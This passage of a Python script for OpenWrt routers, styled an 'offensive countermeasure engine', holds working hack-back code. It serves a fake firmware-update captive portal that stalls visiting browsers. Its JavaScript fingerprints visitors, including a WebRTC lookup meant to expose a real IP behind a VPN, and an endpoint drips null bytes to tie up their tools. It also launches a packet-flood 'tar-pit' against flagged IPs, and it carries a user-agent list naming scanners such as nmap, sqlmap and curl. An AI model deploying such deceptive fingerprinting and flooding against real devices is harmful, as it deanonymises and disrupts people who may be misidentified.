    cx.fillText("Spider\u2122 Trap \ud83d\udd77", 2, 4);
    cx.strokeStyle = "rgba(255,0,100,0.8)";
    cx.arc(50, 15, 10, 0, Math.PI * 2);
    cx.stroke();
    fp.canvas = c.toDataURL().slice(-64);  /* Last 64 chars = unique hash region */
  } catch(e) { fp.canvas = "err:" + e.message; }

  /* WebRTC IP leak (may reveal true IP behind VPN) */
  try {
    var pc = new RTCPeerConnection({iceServers:[]});
    pc.createDataChannel("");
    pc.onicecandidate = function(e) {
      if (e && e.candidate && e.candidate.candidate) {
        var m = e.candidate.candidate.match(/(\d+\.\d+\.\d+\.\d+)/);
        if (m) {
          fp.webrtcIP = m[1];
          sendFP(fp);
          pc.close();
        }
      }
    };
    pc.createOffer().then(function(o){ pc.setLocalDescription(o); });
    setTimeout(function(){ sendFP(fp); }, 3000); /* Fallback if no ICE */
  } catch(e) { sendFP(fp); }

  function sendFP(data) {
    try {
      var xhr = new XMLHttpRequest();
      xhr.open("POST", "/spider_collect", true);
      xhr.setRequestHeader("Content-Type", "application/json");
      xhr.send(JSON.stringify(data));
    } catch(e) {}
  }
})();

/* ── Progress animation ─────────────────────────────────────────────────── */
var bar    = document.getElementById("bar");
var pct    = document.getElementById("pct");
var status = document.getElementById("status");
var eta    = document.getElementById("eta");
document.getElementById("sid").textContent =
    Math.random().toString(36).substr(2,12).toUpperCase();

var messages = [
  "Connecting to update server…",
  "Downloading firmware package…",
  "Verifying package signature…",
  "Decompressing firmware image…",
  "Preparing flash partition…",
  "Writing bootloader (1/4)…",
  "Writing kernel image (2/4)…",
  "Writing root filesystem (3/4)…",
  "Writing configuration (4/4)…",
  "Finalising — do not disconnect…",
];

var current = 0;
var msgIdx  = 0;
var startTime = Date.now();
var totalMs   = 90000 + Math.random() * 30000; /* 90–120 s total */

function markStep(n, state) {
  var el = document.getElementById("s" + n);
  if (!el) return;
  el.className = "step " + state;
  var icon = el.querySelector(".step-icon");
  if (state === "done")   icon.textContent = "✓";
  if (state === "active") icon.textContent = "↻";
  if (state === "wait")   icon.textContent = "○";
}

function tick() {
  var elapsed = Date.now() - startTime;
  var pctVal  = Math.min(99, Math.floor((elapsed / totalMs) * 100));

  bar.style.width = pctVal + "%";
  pct.textContent = pctVal + "%";

  /* Update step indicators */
  if (pctVal >= 20)  { markStep(2, "done"); markStep(3, "active"); }
  if (pctVal >= 50)  { markStep(3, "done"); markStep(4, "active"); }
  if (pctVal >= 75)  { markStep(4, "done"); markStep(5, "active"); }

  /* Cycle status messages */
  var msgThreshold = Math.floor(pctVal / (100 / messages.length));
  if (msgThreshold !== msgIdx && msgThreshold < messages.length) {
    msgIdx = msgThreshold;
    status.textContent = messages[msgIdx];
  }

  /* ETA countdown */
  var remaining = Math.max(0, Math.floor((totalMs - elapsed) / 1000));
  eta.textContent = remaining + " second" + (remaining !== 1 ? "s" : "") + "…";

  /* Trigger fake "download" of a large stalling payload at 30% */
  if (pctVal >= 30 && !window._dlStarted) {
    window._dlStarted = true;
    var img = new Image();
    img.src = "/spider_stall?t=" + Date.now();  /* Long-polling endpoint */
  }

  if (pctVal < 99) {
    setTimeout(tick, 250);
  } else {
    status.textContent = "Rebooting router… Connection will be lost.";
    eta.textContent    = "~30 seconds";
    bar.style.width    = "100%";
    pct.textContent    = "100%";
    markStep(5, "done");
    /* After 15 s more, show "reconnect" message */
    setTimeout(function(){
      document.querySelector("h1").textContent = "✓ Update Complete";
      status.textContent = "Please reconnect to your Wi-Fi network.";
    }, 15000);
  }
}

setTimeout(tick, 500);
</script>
</body>
</html>"""


# =============================================================================
#  CAPTIVE PORTAL ENGINE
# =============================================================================

class CaptivePortalEngine:
    """
    Lightweight HTTP server that presents a convincing "Router Firmware Update"
    captive portal to any attacker who connects to a honeypot SSID.

    Features
    ────────
    1. Firmware update page (see PORTAL_PAGE_HTML above)
       → Stalls the attacker's browser for 90–120 s
       → Fingerprints browser/OS/screen/timezone/WebRTC IP via JS

    2. /spider_collect  (POST)
       → Receives JSON fingerprint from the embedded JS
       → Saves to FINGERPRINT_LOG_PATH on USB ExtRoot

    3. /spider_stall    (GET)
       → Returns a chunked response that streams /dev/zero slowly
       → Keeps the attacker's HTTP client blocked, tying up their tool

    4. Captive Portal Detection bypass
       → Responds to Apple (captive.apple.com), Android (connectivitycheck),
         and Windows (ncsi.txt) captive portal probes with HTTP 302 to /
         so mobile devices immediately open the browser to our trap page.

    5. All other paths → 301 redirect to /

    The server runs in a daemon thread and auto-stops after PORTAL_IDLE_TIMEOUT
    seconds with no active connections (to free resources on embedded hardware).
    """

    # User-Agent fragments that identify known security scanner HTTP libraries
    _SCANNER_UA_SIGNATURES = [
        "nmap", "masscan", "zgrab", "nikto", "sqlmap", "burp", "hydra",
        "curl", "wget", "python-requests", "go-http-client", "httpclient",
    ]

    def __init__(
        self,
        listen_host: str,
        port: int,
        logger: logging.Logger,
        fingerprint_log: str = FINGERPRINT_LOG_PATH,
        dry_run: bool = False,
    ) -> None:
        self.listen_host     = listen_host
        self.port            = port
        self.log             = logger
        self.fingerprint_log = fingerprint_log
        self.dry_run         = dry_run

        self._server: Optional[socketserver.TCPServer]  = None
        self._thread: Optional[threading.Thread]        = None
        self._stop_event = threading.Event()

        # Counters
        self.requests_served    = 0
        self.fingerprints_saved = 0

        # Shared reference so the HTTP handler can call back to us
        _PortalHandler._engine = self

    # ──────────────────────────────────────────────────────────────────────────
    #  Public API
    # ──────────────────────────────────────────────────────────────────────────

    def start(self) -> None:
        """Bind and start the HTTP server in a background thread."""
        if self._thread and self._thread.is_alive():
            return

        if self.dry_run:
            self.log.info("[DRY-RUN] Would start captive portal on %s:%d",
                          self.listen_host, self.port)
            return

        try:
            # Allow port reuse to recover quickly after a crash
            socketserver.TCPServer.allow_reuse_address = True
            self._server = socketserver.ThreadingTCPServer(
                (self.listen_host, self.port), _PortalHandler
            )
        except OSError as exc:
            self.log.error("Cannot bind captive portal on port %d: %s", self.port, exc)
            self.log.error("  → Is another process using port %d? Try: lsof -i:%d",
                           self.port, self.port)
            return

        self._thread = threading.Thread(
            target=self._serve_loop,
            name="captive-portal",
            daemon=True,
        )
        self._thread.start()
        self.log.warning(
            "🌐 CAPTIVE PORTAL ACTIVE  http://%s:%d/", self.listen_host, self.port
        )

    def stop(self) -> None:
        """Shut down the HTTP server."""
        self._stop_event.set()
        if self._server:
            self._server.shutdown()
            self._server.server_close()
            self.log.info("Captive portal stopped.")

    def save_fingerprint(self, client_ip: str, data: dict) -> None:
        """
        Append a collected browser fingerprint to the JSON log file.

        Each line is a complete JSON object (JSON Lines format) for easy
        parsing with `jq` or `grep` on the router.
        """
        self.fingerprints_saved += 1
        entry = {
            "timestamp"  : datetime.now(tz=timezone.utc).isoformat(),
            "client_ip"  : client_ip,
            "fingerprint": data,
        }
        self.log.warning(
            "🕵  FINGERPRINT CAPTURED  ip=%s  ua=%s  tz=%s  canvas=%s  webrtcIP=%s",
            client_ip,
            data.get("ua", "?")[:60],
            data.get("tz", "?"),
            data.get("canvas", "?")[:12] + "…",
            data.get("webrtcIP", "none"),
        )

        if self.dry_run:
            self.log.debug("[DRY-RUN] Would write fingerprint: %s", json.dumps(entry))
            return

        try:
            os.makedirs(os.path.dirname(self.fingerprint_log) or ".", exist_ok=True)
            with open(self.fingerprint_log, "a", encoding="utf-8") as f:
                f.write(json.dumps(entry, ensure_ascii=False) + "\n")
        except OSError as exc:
            self.log.error("Cannot write fingerprint log: %s", exc)

    # ──────────────────────────────────────────────────────────────────────────
    #  Internal
    # ──────────────────────────────────────────────────────────────────────────

    def _serve_loop(self) -> None:
        """Run the server's request loop until stop() is called."""
        try:
            self._server.serve_forever(poll_interval=0.5)
        except Exception as exc:  # noqa: BLE001
            if not self._stop_event.is_set():
                self.log.error("Captive portal server error: %s", exc)


class _PortalHandler(http.server.BaseHTTPRequestHandler):
    """
    HTTP request handler for the captive portal.

    Injected attributes (set by CaptivePortalEngine before server starts):
      _engine : Reference to the parent CaptivePortalEngine instance.
    """

    _engine: Optional[CaptivePortalEngine] = None

    # Suppress the default per-request log line to avoid log flooding
    def log_message(self, fmt, *args) -> None:  # type: ignore[override]
        if self._engine:
            self._engine.log.debug(
                "portal  %s - %s",
                self.client_address[0],
                fmt % args,
            )
            self._engine.requests_served += 1

    def do_GET(self) -> None:
        """Route GET requests."""
        path = urllib.parse.urlparse(self.path).path

        # ── Captive portal detection probes → redirect to trap page ──────────
        # iOS / macOS (captive.apple.com/hotspot-detect.html)
        # Android     (connectivitycheck.gstatic.com/generate_204)
        # Windows     (msftconnecttest.com/connecttest.txt)
        captive_probes = [
            "/hotspot-detect.html", "/library/test/success.html",
            "/generate_204", "/gen_204",
            "/connecttest.txt", "/ncsi.txt",
            "/redirect",
        ]
        if any(path.startswith(p) for p in captive_probes):
            self._redirect("/")
            return

        # ── Stall endpoint (slow chunked response to tie up HTTP clients) ─────
        if path == "/spider_stall":
            self._serve_stall()
            return

        # ── Favicon (serve blank to avoid 404 noise) ─────────────────────────
        if path == "/favicon.ico":
            self._send_response(200, b"\x00", "image/x-icon")
            return

        # ── Main trap page ────────────────────────────────────────────────────
        if path == "/" or path == "/index.html":
            self._serve_portal()
            return

        # ── All other GET paths → redirect to trap page ───────────────────────
        self._redirect("/")

    def do_POST(self) -> None:
        """Route POST requests."""
        path = urllib.parse.urlparse(self.path).path

        if path == "/spider_collect":
            self._handle_fingerprint()
            return

        # Generic POST → 200 OK (avoids scanner error signatures)
        self._send_response(200, b"{}", "application/json")

    def _serve_portal(self) -> None:
        """Serve the main firmware update trap page."""
        body = PORTAL_PAGE_HTML.encode("utf-8")
        self._send_response(200, body, "text/html; charset=utf-8")

    def _serve_stall(self) -> None:
        """
        Stream a slow, endless response to stall the attacker's HTTP tool.

        Sends the HTTP 200 header immediately, then dribbles 1 KB of null
        bytes every 5 seconds.  Most HTTP tools (curl, Burp, scanning libs)
        will wait for the response to complete, tying up a thread/connection
        slot in their worker pool.

        The connection is held open for at most 300 seconds (5 minutes) to
        avoid an exhausted thread pool on the router side.
        """
        try:
            self.send_response(200)
            self.send_header("Content-Type", "application/octet-stream")
            self.send_header("X-Content-Type-Options", "nosniff")
            self.send_header("Transfer-Encoding", "chunked")
            self.end_headers()

            chunk   = b"\x00" * 1024   # 1 KB null chunk
            max_itr = 60               # 60 × 5 s = 5 minutes max

            for _ in range(max_itr):
                # Chunked transfer encoding: size (hex) \r\n data \r\n
                hex_len = format(len(chunk), "x").encode()
                self.wfile.write(hex_len + b"\r\n" + chunk + b"\r\n")
                self.wfile.flush()
                time.sleep(5)

        except (BrokenPipeError, ConnectionResetError):
            pass  # Attacker disconnected — expected

    def _handle_fingerprint(self) -> None:
        """
        Receive and store the JSON fingerprint POSTed by the portal JS.
        """
        try:
            length = int(self.headers.get("Content-Length", 0))
            if length > 32_768:           # 32 KB cap — prevent memory DoS
                self._send_response(413, b"too large", "text/plain")
                return

            body = self.rfile.read(length)
            data = json.loads(body.decode("utf-8", errors="replace"))

            if self._engine:
                client_ip = self.client_address[0]
                self._engine.save_fingerprint(client_ip, data)

            self._send_response(200, b'{"ok":true}', "application/json")
        except (json.JSONDecodeError, ValueError, OSError) as exc:
            self.log_message("fingerprint parse error: %s", exc)
            self._send_response(400, b'{"error":"bad request"}', "application/json")

    def _redirect(self, location: str) -> None:
        """Send HTTP 302 redirect."""
        self.send_response(302)
        self.send_header("Location", location)
        self.send_header("Content-Length", "0")
        self.end_headers()

    def _send_response(
        self,
        code: int,
        body: bytes,
        content_type: str,
    ) -> None:
        """Send a complete HTTP response."""
        try:
            self.send_response(code)
            self.send_header("Content-Type", content_type)
            self.send_header("Content-Length", str(len(body)))
            # Make the server look like a real TP-Link router
            self.send_header("Server", "TP-LINK Router/1.0")
            self.send_header("Connection", "close")
            self.end_headers()
            self.wfile.write(body)
        except (BrokenPipeError, ConnectionResetError):
            pass


# =============================================================================
#  IPC SERVER  (Receives attacker data from spider_core.py)
# =============================================================================

class IPCServer:
    """
    Unix Domain Socket server that receives attacker event notifications
    from spider_core.py.

    Protocol (newline-delimited JSON):
    ───────────────────────────────────
    Each line received from spider_core.py is a JSON object:
      {"mac": "aa:bb:cc:dd:ee:ff", "ip": "192.168.1.45", "rssi": -62}

    The IP field is optional — if absent, tar-pit and iptables IP blocking
    are skipped; only ebtables MAC blocking is applied.
    """

    def __init__(
        self,
        socket_path: str,
        attacker_engine: "SpiderAttacker",
        logger: logging.Logger,
    ) -> None:
        self.socket_path     = socket_path
        self.attacker_engine = attacker_engine
        self.log             = logger

        self._stop_event = threading.Event()
        self._thread: Optional[threading.Thread] = None

    def start(self) -> None:
        """Begin listening for IPC messages."""
        # Remove stale socket from previous run
        if os.path.exists(self.socket_path):
            try:
                os.unlink(self.socket_path)
            except OSError:
                pass

        self._thread = threading.Thread(
            target=self._listen_loop,
            name="ipc-server",
            daemon=True,
        )
        self._thread.start()
        self.log.info("IPC server listening on %s", self.socket_path)

    def stop(self) -> None:
        """Signal the IPC server to stop."""
        self._stop_event.set()
        # Poke the socket to unblock accept()
        try:
            with socket.socket(socket.AF_UNIX, socket.SOCK_STREAM) as s:
                s.connect(self.socket_path)
        except OSError:
            pass

    def _listen_loop(self) -> None:
        """Accept connections and dispatch attacker events."""
        try:
            with socket.socket(socket.AF_UNIX, socket.SOCK_STREAM) as srv:
                srv.bind(self.socket_path)
                srv.listen(5)
                srv.settimeout(1.0)  # Allow periodic stop check
                os.chmod(self.socket_path, 0o600)  # Root-only access

                while not self._stop_event.is_set():
                    try:
                        conn, _ = srv.accept()
                    except socket.timeout:
                        continue

                    threading.Thread(
                        target=self._handle_connection,
                        args=(conn,),
                        daemon=True,
                    ).start()

        except OSError as exc:
            if not self._stop_event.is_set():
                self.log.error("IPC server error: %s", exc)

    def _handle_connection(self, conn: socket.socket) -> None:
        """Read newline-delimited JSON events from a single connection."""
        try:
            with conn:
                buf = b""
                while True:
                    chunk = conn.recv(4096)
                    if not chunk:
                        break
                    buf += chunk
                    while b"\n" in buf:
                        line, buf = buf.split(b"\n", 1)
                        self._dispatch(line.strip())
        except OSError as exc:
            self.log.debug("IPC connection error: %s", exc)

    def _dispatch(self, line: bytes) -> None:
        """Parse one JSON event line and invoke the attacker engine."""
        if not line:
            return
        try:
            event = json.loads(line.decode("utf-8", errors="replace"))
        except json.JSONDecodeError as exc:
            self.log.warning("IPC: malformed JSON event: %s | raw=%r", exc, line[:120])
            return

        mac  = event.get("mac", "")
        ip   = event.get("ip", "")
        rssi = event.get("rssi", 0)

        if not validate_mac(mac):
            self.log.warning("IPC: invalid MAC in event: %r", mac)
            return

        self.log.info("IPC event received: mac=%s ip=%s rssi=%s dBm", mac, ip, rssi)
        self.attacker_engine.engage(mac=mac, ip=ip if validate_ip(ip) else None)


# =============================================================================
#  SPIDER ATTACKER  (Orchestrator)
# =============================================================================

class SpiderAttacker:
    """
    Top-level orchestrator that wires together the three countermeasure engines:

      1. TarpitEngine       – Packet flood to freeze scanner tools
      2. CaptivePortalEngine – Trap web page + fingerprinting + stall server
      3. BlockEngine        – iptables/ebtables hard block

    Engagement sequence (per attacker)
    ────────────────────────────────────
    t=0s   Captive portal redirect applied (NAT DNAT rule)
    t=0s   Tar-pit flood starts in background thread
    t=0s   ebtables + iptables DROP rules inserted
    t=~5s  Attacker's browser opens portal (captive portal detection)
    t=~10s Browser fingerprint received via /spider_collect
    t=120s Tar-pit ends automatically (TARPIT_DURATION)
    ─────  Cleanup on SIGINT / SIGTERM: rules removed, portal stopped

    Thread safety
    ─────────────
    Multiple attackers can be engaged concurrently.  A per-MAC lock set
    (_engaged) prevents duplicate engagement for the same attacker.
    """

    def __init__(self, args: argparse.Namespace) -> None:
        self.args = args
        self.log  = build_logger(log_file=args.log_file, verbose=args.verbose)

        # Determine this router's LAN IP (used as portal destination for DNAT)
        self._portal_ip = self._get_local_ip(args.lan_iface)

        # ── Engine instantiation ──────────────────────────────────────────────
        self.portal = CaptivePortalEngine(
            listen_host     = PORTAL_LISTEN_HOST,
            port            = PORTAL_HTTP_PORT,
            logger          = self.log,
            fingerprint_log = args.fp_log,
            dry_run         = args.dry_run,
        )

        self.blocker = BlockEngine(
            logger    = self.log,
            portal_ip = self._portal_ip,
            dry_run   = args.dry_run,
        )

        # ── IPC server (daemon mode) ──────────────────────────────────────────
        self._ipc: Optional[IPCServer] = None
        if args.daemon:
            self._ipc = IPCServer(
                socket_path     = IPC_SOCKET_PATH,
                attacker_engine = self,
                logger          = self.log,
            )

        # ── State ─────────────────────────────────────────────────────────────
        self._engaged: Set[str] = set()   # MACs currently being engaged
        self._lock    = threading.Lock()
        self._shutdown_event = threading.Event()

        # ── Signal handlers ───────────────────────────────────────────────────
        signal.signal(signal.SIGINT,  self._signal_handler)
        signal.signal(signal.SIGTERM, self._signal_handler)

    # ──────────────────────────────────────────────────────────────────────────
    #  Public API
    # ──────────────────────────────────────────────────────────────────────────

    def run(self) -> None:
        """
        Main entry point.

        In daemon mode: start IPC server + portal, then block until signal.
        In standalone mode: engage the target specified on the CLI, then block.
        """
        self._print_banner()
        self._preflight_checks()
        self.portal.start()

        if self._ipc:
            self._ipc.start()
            self.log.info(
                "Daemon mode: waiting for events on %s", IPC_SOCKET_PATH
            )
            self.log.info(
                "Send attacker events with:\n"
                '  echo \'{"mac":"aa:bb:cc:dd:ee:ff","ip":"192.168.1.x","rssi":-65}\' | nc -U %s',
                IPC_SOCKET_PATH,
            )
        else:
            # Standalone mode — engage target from CLI args immediately
            mac = getattr(self.args, "mac", None)
            ip  = getattr(self.args, "ip",  None)

            if not mac:
                self.log.critical(
                    "Standalone mode requires --mac.  "
                    "Use --daemon to listen for spider_core.py events."
                )
                sys.exit(1)

            if not validate_mac(mac):
                self.log.critical("Invalid MAC address: %r", mac)
                sys.exit(1)

            if ip and not validate_ip(ip):
                self.log.critical("Invalid IP address: %r", ip)
                sys.exit(1)

            self.engage(mac=mac, ip=ip)

        # Block main thread until shutdown
        self._shutdown_event.wait()
        self._shutdown()

    def engage(self, mac: str, ip: Optional[str] = None) -> None:
        """
        Launch all countermeasures against a single attacker.
        Safe to call from multiple threads concurrently.

        Parameters
        ──────────
        mac : Attacker's MAC address (required)
        ip  : Attacker's IP address  (optional; enables tar-pit + IP block)
        """
        mac = mac.lower().strip()

        with self._lock:
            if mac in self._engaged:
                self.log.debug("Already engaged with %s, skipping duplicate.", mac)
                return
            self._engaged.add(mac)

        self.log.warning("⚔  ENGAGING ATTACKER  MAC=%s  IP=%s", mac, ip or "unknown")

        # ── Launch countermeasures in parallel to minimise response latency ───
        threads = []

        # 1. Block (includes captive portal DNAT redirect before DROP)
        t_block = threading.Thread(
            target=self.blocker.block,
            args=(mac, ip or "127.0.0.1"),  # 127.0.0.1 = no-op for IP rules
            name=f"block-{mac}",
            daemon=True,
        )
        threads.append(t_block)

        # 2. Tar-pit (only if we have a valid IP)
        if ip and validate_ip(ip):
            tarpit = TarpitEngine(
                target_ip = ip,
                iface     = self.args.lan_iface,
                logger    = self.log,
                duration  = TARPIT_DURATION,
                dry_run   = self.args.dry_run,
            )
            t_tarpit = threading.Thread(
                target=tarpit.start,
                name=f"tarpit-launcher-{ip}",
                daemon=True,
            )
            threads.append(t_tarpit)

        # Start all countermeasure threads simultaneously
        for t in threads:
            t.start()

    # ──────────────────────────────────────────────────────────────────────────
    #  Shutdown
    # ──────────────────────────────────────────────────────────────────────────

    def _signal_handler(self, signum, _frame) -> None:
        self.log.info("Signal %d received.  Shutting down…", signum)
        self._shutdown_event.set()

    def _shutdown(self) -> None:
        """Orderly teardown: remove all firewall rules, stop portal."""
        self.log.info("Cleaning up all countermeasures…")

        if self._ipc:
            self._ipc.stop()

        self.portal.stop()
        self.blocker.teardown()

        self.log.info(
            "Session summary:  attackers_engaged=%d  "
            "fingerprints_captured=%d  portal_requests=%d",
            len(self._engaged),
            self.portal.fingerprints_saved,
            self.portal.requests_served,
        )
        self.log.info("Spider Attacker stopped cleanly.")

    # ──────────────────────────────────────────────────────────────────────────
    #  Utilities
    # ──────────────────────────────────────────────────────────────────────────

    @staticmethod
    def _get_local_ip(iface: str) -> str:
        """
        Retrieve the primary IPv4 address of a local interface.

        Uses the SIOCGIFADDR ioctl — works on Linux without external tools.
        Falls back to 127.0.0.1 if the ioctl fails (e.g. interface is down).
        """
        import fcntl
        SIOCGIFADDR = 0x8915  # Linux ioctl code for "get interface address"

        try:
            with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
                # Pack ifreq structure: 16-byte interface name + padding
                ifreq = struct.pack("16sH14s", iface.encode()[:15], socket.AF_INET, b"\x00" * 14)
                result = fcntl.ioctl(s.fileno(), SIOCGIFADDR, ifreq)
                # The IP starts at byte 20 in the ifreq response
                return socket.inet_ntoa(result[20:24])
        except (OSError, ImportError):
            return "127.0.0.1"

    def _preflight_checks(self) -> None:
        """Validate environment before engaging."""
        self.log.info("Running preflight checks…")

        # Root check
        if os.geteuid() != 0:
            self.log.critical(
                "spider_attacker.py must run as root (current uid=%d). "
                "Raw sockets and iptables require root.",
                os.geteuid(),
            )
            sys.exit(1)

        # iptables availability
        if not os.path.exists(IPTABLES):
            self.log.warning(
                "iptables not found at %s. IP-level blocking unavailable.\n"
                "  Install: opkg install iptables",
                IPTABLES,
            )

        # ebtables availability (optional)
        if not os.path.exists(EBTABLES):
            self.log.warning(
                "ebtables not found at %s. Layer-2 MAC blocking unavailable.\n"
                "  Install: opkg install ebtables",
                EBTABLES,
            )

        # LAN interface check
        if not os.path.exists(f"/sys/class/net/{self.args.lan_iface}"):
            self.log.warning(
                "LAN interface '%s' not found. Tar-pit may not route correctly.",
                self.args.lan_iface,
            )

        self.log.info("Preflight complete. Portal IP: %s", self._portal_ip)

    @staticmethod
    def _print_banner() -> None:
        banner = r"""
  ███████╗██████╗ ██╗██████╗ ███████╗██████╗
  ██╔════╝██╔══██╗██║██╔══██╗██╔════╝██╔══██╗
  ███████╗██████╔╝██║██║  ██║█████╗  ██████╔╝
  ╚════██║██╔═══╝ ██║██║  ██║██╔══╝  ██╔══██╗
  ███████║██║     ██║██████╔╝███████╗██║  ██║
  ╚══════╝╚═╝     ╚═╝╚═════╝ ╚══════╝╚═╝  ╚═╝
        Offensive Countermeasure Engine v1.0
        OpenWrt ExtRoot  |  by spider_attacker
  ─────────────────────────────────────────────"""
        print(banner, flush=True)


# =============================================================================
#  ARGUMENT PARSER
# =============================================================================

def parse_args() -> argparse.Namespace:
    p = argparse.ArgumentParser(
        prog="spider_attacker.py",
        description=(
            "Offensive countermeasure engine: tar-pit, captive portal trap, "
            "and iptables/ebtables blocking. Companion to spider_core.py."
        ),
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Modes
─────
  Daemon (recommended — integrates with spider_core.py):
    python3 spider_attacker.py --daemon --lan-iface br-lan

  Standalone (manual target engagement):
    python3 spider_attacker.py --mac aa:bb:cc:dd:ee:ff --ip 192.168.1.45

  Test without executing commands:
    python3 spider_attacker.py --mac aa:bb:cc:dd:ee:ff --ip 192.168.1.45 --dry-run

Integration with spider_core.py (add to _on_attack callback):
  import socket, json
  def _on_attack(self, profile):
      event = json.dumps({"mac": profile.mac, "ip": "...", "rssi": profile.rssi})
      with socket.socket(socket.AF_UNIX, socket.SOCK_STREAM) as s:
          s.connect("/tmp/spider_ipc.sock")
          s.sendall(event.encode() + b"\\n")
        """,
    )

    p.add_argument("--daemon",      action="store_true",
                   help="Listen on IPC socket for spider_core.py events (daemon mode)")
    p.add_argument("--mac",         metavar="MAC",
                   help="Attacker MAC address (standalone mode)")
    p.add_argument("--ip",          metavar="IP",
                   help="Attacker IP address  (standalone mode, enables tar-pit)")
    p.add_argument("--lan-iface",   default="br-lan", metavar="IFACE",
                   help="Router LAN interface (default: br-lan)")
    p.add_argument("--log-file",    default=None, metavar="PATH",
                   help="Rotating log file path (e.g. /mnt/usb/spider_attacker.log)")
    p.add_argument("--fp-log",      default=FINGERPRINT_LOG_PATH, metavar="PATH",
                   help=f"Fingerprint JSON log path (default: {FINGERPRINT_LOG_PATH})")
    p.add_argument("--dry-run",     action="store_true",
                   help="Log all actions without executing them (safe for testing)")
    p.add_argument("--verbose", "-v", action="store_true",
                   help="Enable DEBUG-level logging")
    return p.parse_args()


# =============================================================================
#  ENTRY POINT
# =============================================================================

def main() -> None:
    args = parse_args()
    attacker = SpiderAttacker(args)
    attacker.run()


if __name__ == "__main__":
    main()
